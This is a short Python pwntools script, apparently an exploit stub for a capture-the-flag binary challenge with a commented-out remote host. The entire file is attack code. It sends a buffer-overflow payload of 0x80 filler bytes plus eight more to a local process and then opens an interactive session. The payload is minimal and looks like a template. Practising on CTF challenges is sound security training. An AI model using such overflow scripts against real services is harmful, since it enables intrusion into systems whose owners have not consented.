#!/usr/bin/env python3

from pwn import *

BINARY = './dist/chall'
HOST = 'localhost'#'chall.agrihack.my.id'
PORT = 31247

elf = context.binary = ELF(BINARY)

# p = connect(HOST, PORT)
p = process(BINARY)

payload = flat(
    b'A'*0x80,
    b'B'*0x8
)

p.recvuntil(b': ')
p.send(payload)
p.send(b'\n')

p.interactive()
